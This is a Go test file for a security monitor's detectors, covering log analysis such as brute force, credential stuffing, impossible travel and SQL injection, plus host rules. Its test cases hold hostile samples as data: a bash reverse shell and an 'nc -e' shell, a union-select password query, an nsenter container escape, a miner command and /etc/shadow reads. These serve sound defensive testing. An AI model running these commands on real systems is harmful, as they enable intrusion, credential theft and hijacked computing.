// Kestiro Copyright 2026. Licensed under the Apache License, Version 2.0.

package shield

import (
	"encoding/json"
	"fmt"
	"runtime"
	"strings"
	"testing"
	"time"
)

var t0 = time.Date(2026, 12, 1, 10, 0, 0, 0, time.UTC)

func combined(ip, user string, at time.Time, method, path string, status int, ua string) string {
	if user == "" {
		user = "-"
	}
	return fmt.Sprintf(`%s - %s [%s] "%s %s HTTP/1.1" %d 512 "-" "%s"`, ip, user, at.Format("02/Jan/2006:15:04:05 -0700"), method, path, status, ua)
}

func rules(evs []Event) map[string]int {
	m := map[string]int{}
	for _, e := range evs {
		m[e.RuleID]++
	}
	return m
}

func analyze(t *testing.T, text, format string) []Event {
	t.Helper()
	entries, _, err := ParseLogs(strings.NewReader(text), format)
	if err != nil {
		t.Fatal(err)
	}
	return AnalyzeLogs(entries, DefaultLogThresholds())
}

// benignTraffic is ordinary use: a few people browsing and signing in, one
// typo'd password, a handful of not-found pages.
func benignTraffic() []string {
	var lines []string
	for i := 0; i < 200; i++ {
		ip := fmt.Sprintf("198.51.100.%d", i%20+1)
		at := t0.Add(time.Duration(i) * 3 * time.Second)
		lines = append(lines, combined(ip, "", at, "GET", fmt.Sprintf("/products/%d", i%7+1), 200, "Mozilla/5.0"))
		if i%40 == 0 {
			lines = append(lines, combined(ip, "", at, "GET", "/favicon.ico", 404, "Mozilla/5.0"))
			lines = append(lines, combined(ip, "", at, "POST", "/login", 401, "Mozilla/5.0"))
			lines = append(lines, combined(ip, "", at.Add(5*time.Second), "POST", "/login", 302, "Mozilla/5.0"))
		}
	}
	return lines
}

func TestREQ_MON006_BenignTrafficStaysQuiet(t *testing.T) {
	evs := analyze(t, strings.Join(benignTraffic(), "\n"), FormatAuto)
	if len(evs) != 0 {
		t.Fatalf("benign traffic raised alerts: %v", rules(evs))
	}
}

func TestREQ_MON006_BruteForceInWebServerLog(t *testing.T) {
	lines := benignTraffic()
	for i := 0; i < 12; i++ {
		lines = append(lines, combined("203.0.113.66", "", t0.Add(time.Duration(i)*10*time.Second), "POST", "/wp-login.php", 401, "python-requests/2.31"))
	}
	evs := analyze(t, strings.Join(lines, "\n"), FormatCombined)
	r := rules(evs)
	if r["logs.brute_force"] != 1 || len(evs) != 1 {
		t.Fatalf("got %v", r)
	}
	if evs[0].ClientIP != "203.0.113.66" || evs[0].Source != SourceLog || evs[0].Action != ActionAlert {
		t.Fatalf("event: %+v", evs[0])
	}
}

func TestREQ_MON006_CredentialStuffingInJSONLog(t *testing.T) {
	var b strings.Builder
	for i := 0; i < 8; i++ {
		rec := map[string]any{"timestamp": t0.Add(time.Duration(i) * 20 * time.Second).Format(time.RFC3339),
			"client_ip": "203.0.113.9", "event": "login_failed", "outcome": "failure",
			"username": fmt.Sprintf("user%d@example.com", i), "path": "/api/session", "method": "POST", "status": 401}
		j, _ := json.Marshal(rec)
		b.Write(j)
		b.WriteByte('\n')
	}
	evs := analyze(t, b.String(), FormatAuto)
	if r := rules(evs); r["logs.credential_stuffing"] != 1 {
		t.Fatalf("got %v", r)
	}
	// Distributed: many accounts failing from many addresses.
	b.Reset()
	for i := 0; i < 25; i++ {
		rec := map[string]any{"ts": t0.Add(time.Duration(i) * 5 * time.Second).Unix(),
			"ip": fmt.Sprintf("192.0.2.%d", i+1), "event": "signin", "success": false, "user": fmt.Sprintf("acct%d", i)}
		j, _ := json.Marshal(rec)
		b.Write(j)
		b.WriteByte('\n')
	}
	evs = analyze(t, b.String(), FormatJSON)
	if r := rules(evs); r["logs.credential_stuffing"] != 1 {
		t.Fatalf("distributed: got %v", r)
	}
}

func TestREQ_MON006_ScrapingAndEnumeration(t *testing.T) {
	var lines []string
	for i := 0; i < 320; i++ {
		lines = append(lines, combined("203.0.113.20", "", t0.Add(time.Duration(i)*150*time.Millisecond), "GET", fmt.Sprintf("/catalog/item-%d", i), 200, "Mozilla/5.0"))
	}
	for i := 0; i < 35; i++ {
		lines = append(lines, combined("203.0.113.30", "", t0.Add(time.Duration(i)*time.Second), "GET", fmt.Sprintf("/admin%d.php", i), 404, "Mozilla/5.0"))
	}
	for i := 0; i < 30; i++ {
		lines = append(lines, combined("203.0.113.40", "", t0.Add(time.Duration(i)*2*time.Second), "GET", fmt.Sprintf("/api/invoices/%d", 1000+i), 200, "Mozilla/5.0"))
	}
	r := rules(analyze(t, strings.Join(lines, "\n"), FormatCombined))
	if r["logs.scraping"] < 1 || r["logs.enumeration"] != 1 || r["logs.id_enumeration"] != 1 {
		t.Fatalf("got %v", r)
	}
}

func TestREQ_MON006_ImpossibleTravelInOTLP(t *testing.T) {
	rec := func(at time.Time, lat, lon float64) map[string]any {
		attrs := []map[string]any{
			{"key": "enduser.id", "value": map[string]any{"stringValue": "alice"}},
			{"key": "event.name", "value": map[string]any{"stringValue": "user.login"}},
			{"key": "event.outcome", "value": map[string]any{"stringValue": "success"}},
			{"key": "client.address", "value": map[string]any{"stringValue": "203.0.113.5"}},
			{"key": "client.geo.location.lat", "value": map[string]any{"doubleValue": lat}},
			{"key": "client.geo.location.lon", "value": map[string]any{"doubleValue": lon}},
		}
		return map[string]any{"timeUnixNano": fmt.Sprint(at.UnixNano()), "attributes": attrs}
	}
	doc := map[string]any{"resourceLogs": []any{map[string]any{"scopeLogs": []any{map[string]any{"logRecords": []any{
		rec(t0, 51.5, -0.12),                    // London
		rec(t0.Add(40*time.Minute), 40.7, -74),  // New York 40 minutes later
		rec(t0.Add(48*time.Hour), 40.7, -74.01), // stays put
	}}}}}}
	b, _ := json.Marshal(doc)
	evs := analyze(t, string(b), FormatAuto)
	if r := rules(evs); r["logs.impossible_travel"] != 1 || len(evs) != 1 {
		t.Fatalf("got %v", r)
	}
	// A normal flight is not impossible.
	doc = map[string]any{"resourceLogs": []any{map[string]any{"scopeLogs": []any{map[string]any{"logRecords": []any{
		rec(t0, 51.5, -0.12), rec(t0.Add(9*time.Hour), 40.7, -74),
	}}}}}}
	b, _ = json.Marshal(doc)
	if evs := analyze(t, string(b), FormatOTLP); len(evs) != 0 {
		t.Fatalf("flight flagged: %v", rules(evs))
	}
}

func TestREQ_MON006_AttacksSeenInLogsAndCloudTrail(t *testing.T) {
	lines := []string{
		combined("203.0.113.70", "", t0, "GET", "/search?q=1%27%20union%20select%20password%20from%20users--", 200, "sqlmap/1.7"),
		combined("203.0.113.70", "", t0.Add(time.Second), "GET", "/search?q=shoes", 200, "Mozilla/5.0"),
	}
	r := rules(analyze(t, strings.Join(lines, "\n"), FormatCombined))
	if r["sqli.union"] != 1 || r["bot.scanner"] != 1 {
		t.Fatalf("got %v", r)
	}
	ct := map[string]any{"Records": []any{}}
	var recs []any
	for i := 0; i < 11; i++ {
		recs = append(recs, map[string]any{"eventTime": t0.Add(time.Duration(i) * 10 * time.Second).Format(time.RFC3339),
			"eventName": "ConsoleLogin", "sourceIPAddress": "198.18.0.7", "userIdentity": map[string]any{"userName": "root"},
			"responseElements": map[string]any{"ConsoleLogin": "Failure"}})
	}
	ct["Records"] = recs
	b, _ := json.Marshal(ct)
	if r := rules(analyze(t, string(b), FormatAuto)); r["logs.brute_force"] != 1 {
		t.Fatalf("cloudtrail: %v", r)
	}
}

func TestParseLogsSkipsJunk(t *testing.T) {
	entries, skipped, err := ParseLogs(strings.NewReader("not a log line\n"+combined("1.2.3.4", "", t0, "GET", "/", 200, "x")), FormatCombined)
	if err != nil || len(entries) != 1 || skipped != 1 {
		t.Fatalf("%v %d %d", err, len(entries), skipped)
	}
	if _, _, err := ParseLogs(strings.NewReader(""), "syslog"); err == nil {
		t.Fatal("unknown format accepted")
	}
}

// ---------------------------------------------------------------------------
// MON-001 host rules (the portable part of the sensor)

func TestREQ_MON001_HostRules(t *testing.T) {
	cases := []struct {
		name string
		ev   HostEvent
		rule string // "" means no hit
	}{
		{"reverse shell", HostEvent{Kind: HostExec, Comm: "bash", Args: []string{"bash", "-c", "bash -i >& /dev/tcp/203.0.113.4/4444 0>&1"}}, "host.reverse_shell"},
		{"nc -e", HostEvent{Kind: HostExec, Comm: "nc", Args: []string{"nc", "203.0.113.4", "4444", "-e", "/bin/sh"}}, "host.reverse_shell"},
		{"interactive bash in a terminal", HostEvent{Kind: HostExec, Comm: "bash", Args: []string{"bash", "--login"}}, ""},
		{"bash -i in a terminal", HostEvent{Kind: HostExec, Comm: "bash", Args: []string{"/bin/bash", "-i"}, Terminal: true}, ""},
		{"an editor asks a shell for its settings", HostEvent{Kind: HostExec, Comm: "bash", Args: []string{"/bin/bash", "-i", "-l", "-c", "env"}}, ""},
		{"bash -i behind a pipe", HostEvent{Kind: HostExec, Comm: "bash", Args: []string{"/bin/bash", "-i"}}, "host.reverse_shell"},
		{"miner by name", HostEvent{Kind: HostExec, Comm: "xmrig", Exe: "/tmp/.x/xmrig", Args: []string{"/tmp/.x/xmrig"}}, "host.crypto_miner"},
		{"miner by pool", HostEvent{Kind: HostExec, Comm: "kworker", Args: []string{"./kworker", "-o", "stratum+tcp://pool.example:3333"}}, "host.crypto_miner"},
		{"benign worker", HostEvent{Kind: HostExec, Comm: "python3", Args: []string{"python3", "worker.py", "--queue", "mining-reports"}}, ""},
		{"web shell", HostEvent{Kind: HostExec, Comm: "sh", ParentComm: "php-fpm", Args: []string{"sh", "-c", "id"}}, "host.web_shell"},
		{"node runs a build tool", HostEvent{Kind: HostExec, Comm: "git", ParentComm: "node", Args: []string{"git", "status"}}, ""},
		{"privilege escalation", HostEvent{Kind: HostUIDChange, Comm: "exploit", UID: 1000, EUID: 0, PID: 4242}, "host.privilege_escalation"},
		{"sudo is expected", HostEvent{Kind: HostUIDChange, Comm: "sudo", Exe: "/usr/bin/sudo", UID: 1000, EUID: 0, Allowed: true}, ""},
		{"a program that calls itself sudo", HostEvent{Kind: HostUIDChange, Comm: "sudo", Exe: "/tmp/sudo", UID: 1000, EUID: 0}, "host.privilege_escalation"},
		{"a program that calls itself sshd", HostEvent{Kind: HostFileAccess, Comm: "sshd", Exe: "/tmp/sshd", PID: 7, Path: "/etc/shadow"}, "host.sensitive_file"},
		{"sshd checks a password", HostEvent{Kind: HostFileAccess, Comm: "sshd", Exe: "/usr/sbin/sshd", PID: 7, Path: "/etc/shadow", Allowed: true}, ""},
		{"container escape", HostEvent{Kind: HostExec, Comm: "nsenter", Args: []string{"nsenter", "-t", "1", "-m", "-u", "-n", "-i", "sh"}, InContainer: true}, "host.container_escape"},
		{"nsenter into a sibling", HostEvent{Kind: HostExec, Comm: "nsenter", Args: []string{"nsenter", "-t", "3121", "-n", "ip", "a"}}, ""},
		{"mining pool port", HostEvent{Kind: HostConnect, Remote: "203.0.113.50:3333"}, "host.mining_pool"},
		{"https connection", HostEvent{Kind: HostConnect, Remote: "203.0.113.50:443"}, ""},
		{"sensitive file", HostEvent{Kind: HostFileAccess, Path: "/etc/shadow"}, "host.sensitive_file"},
	}
	for _, c := range cases {
		hits := AnalyzeHostEvent(c.ev)
		got := ""
		if len(hits) > 0 {
			got = hits[0].RuleID
		}
		if got != c.rule {
			t.Errorf("%s: got %q, want %q", c.name, got, c.rule)
		}
	}
	h := AnalyzeHostEvent(cases[0].ev)[0]
	e := HostEventToEvent(cases[0].ev, h)
	if e.Source != SourceSensor || e.Category != CatHost || e.Action != ActionAlert {
		t.Fatalf("event: %+v", e)
	}
}

func TestParseProcNetTCP(t *testing.T) {
	table := `  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   0: 00000000:1F90 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 1001 1 0
   1: 0100007F:1F90 0100007F:D431 01 00000000:00000000 00:00000000 00000000     0        0 1002 1 0
   2: 0A00000A:9C40 3200710C:0D05 01 00000000:00000000 00:00000000 00000000  1000        0 1003 1 0
   3: 0A00000A:1F90 0700A8C0:C350 01 00000000:00000000 00:00000000 00000000     0        0 1004 1 0
   4: 0A00000A:9C42 3200710C:0D05 06 00000000:00000000 03:00000A10 00000000     0        0 0 3 0
   5: 0A00000A:9C43 FEA9FEA9:0050 02 00000001:00000000 01:00000064 00000000  1000        0 1005 1 0
   6: 0A00000A:9C44 0700A8C0:C351 03 00000000:00000000 01:00000064 00000000     0        0 0 1 0
`
	socks, err := ParseProcNetTCP(strings.NewReader(table))
	if err != nil || len(socks) != 7 {
		t.Fatalf("%v %d", err, len(socks))
	}
	if socks[2].Local.String() != "10.0.0.10:40000" || socks[2].Remote.String() != "12.113.0.50:3333" || socks[2].UID != 1000 {
		t.Fatalf("parsed %+v", socks[2])
	}
	out := OutboundConnections(socks)
	// Open, just closed and just started; not the ones others opened.
	if len(out) != 3 || out[0].Inode != 1003 || out[1].Remote.Port() != 3333 || out[2].Remote.String() != "169.254.169.254:80" {
		t.Fatalf("outbound: %+v", out)
	}
	v6 := `  sl  local_address                         remote_address                        st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   0: 0000000000000000FFFF00000A00000A:9C41 0000000000000000FFFF00003200710C:01BB 01 00000000:00000000 00:00000000 00000000  1000        0 2001 1 0
`
	s6, err := ParseProcNetTCP(strings.NewReader(v6))
	if err != nil || len(s6) != 1 || s6[0].Remote.String() != "12.113.0.50:443" {
		t.Fatalf("v6: %v %+v", err, s6)
	}
}

func TestSensorStatusAndUnit(t *testing.T) {
	st := CheckSensor()
	if runtime.GOOS != "linux" {
		if st.Supported || !strings.Contains(st.Message, "Linux") {
			t.Fatalf("status on %s: %+v", runtime.GOOS, st)
		}
		if err := RunSensor(t.Context(), func(HostEvent) {}); err != ErrSensorUnsupported {
			t.Fatalf("RunSensor on %s: %v", runtime.GOOS, err)
		}
	}
	if st.Message == "" {
		t.Fatal("no message")
	}
	dir := t.TempDir()
	exe := "/usr/local/bin/kestiro"
	if runtime.GOOS == "windows" {
		exe = `C:\kestiro\kestiro.exe`
	}
	p, err := InstallSensorUnit(dir, exe, dir)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.HasSuffix(p, SensorUnitName) || !strings.Contains(SensorUnit(exe, dir), "runtime sensor run") || SensorServiceHome(dir) != dir {
		t.Fatalf("unit: %s", p)
	}
	if _, err := InstallSensorUnit(dir, "kestiro", dir); err == nil {
		t.Fatal("relative program path accepted")
	}
	if _, err := InstallSensorUnit(dir, exe, "home"); err == nil {
		t.Fatal("relative folder accepted")
	}
}

func TestREQ_MON007_TheNearestStarterOfAProgramDecides(t *testing.T) {
	for _, c := range []struct {
		parent string
		want   string
	}{{"nginx", ActorService}, {"sshd-session", ActorHuman}, {"systemd", ActorUnknown}} {
		he := HostEvent{Kind: HostExec, PID: 1 << 30, Comm: "sh", ParentComm: c.parent}
		if e := HostEventToEvent(he, hostHit("host.web_shell", "", "high", "")); e.ActorKind != c.want {
			t.Errorf("started by %s: %q, want %q", c.parent, e.ActorKind, c.want)
		}
	}
}

func TestREQ_MON001_OnlySystemFilesCountAsSystemPrograms(t *testing.T) {
	for path, want := range map[string]bool{
		"/usr/bin/sudo": true, "/usr/lib/cargo/bin/sudo": true, "/usr/bin/sudo (deleted)": true, "/bin/su": true,
		"/usr/lib/dbus-1.0/dbus-daemon-launch-helper": true, "/snap/snapd/123/usr/lib/snapd/snap-confine": true,
		"/tmp/sudo": false, "/home/ana/usr/bin/sudo": false, "/usr/bin/../../tmp/sudo": false, "/usr/bin/python3": false, "sudo": false, "": false, "/memfd:sudo (deleted)": false,
	} {
		if got := systemProgram(path, rootPrograms); got != want {
			t.Errorf("%q: %v, want %v", path, got, want)
		}
	}
}

// TestREQ_MON001_BlockModeSparesThePeopleWhoRunTheComputer: a command on the
// computer itself is reported, and only a process in a container is ended.
func TestREQ_MON001_BlockModeSparesThePeopleWhoRunTheComputer(t *testing.T) {
	p := DefaultPolicy()
	if err := SetLayer(&p, LayerHost, ModeBlock, ""); err != nil {
		t.Fatal(err)
	}
	var ended []int
	g := &HostGuard{Policy: func() Policy { return p }, Stop: func(e HostEvent) error { ended = append(ended, e.PID); return nil }}
	at := time.Now()
	for i, e := range []HostEvent{
		{Kind: HostExec, Comm: "docker", Args: []string{"docker", "run", "-v", "/var/run/docker.sock:/var/run/docker.sock", "proxy"}},
		{Kind: HostExec, Comm: "mount", Args: []string{"mount", "/dev/sdb1", "/mnt"}},
		{Kind: HostUIDChange, Comm: "helper", UID: 1000, spare: "it is installed as a system program"},
		{Kind: HostExec, Comm: "mount", Args: []string{"mount", "/dev/sdb1", "/mnt"}, InContainer: true},
		{Kind: HostSyscall, Comm: "x", Call: "mounted a file system", InContainer: true},
		{Kind: HostUIDChange, Comm: "sudo", Exe: "/tmp/sudo", UID: 1000},
	} {
		e.PID, e.Time = i+100, at
		if evs := g.Handle(e); len(evs) != 1 || (evs[0].Action == ActionBlocked) != (i >= 3) {
			t.Errorf("%d: %+v", i, evs)
		}
	}
	if len(ended) != 3 {
		t.Errorf("ended %v", ended)
	}
}
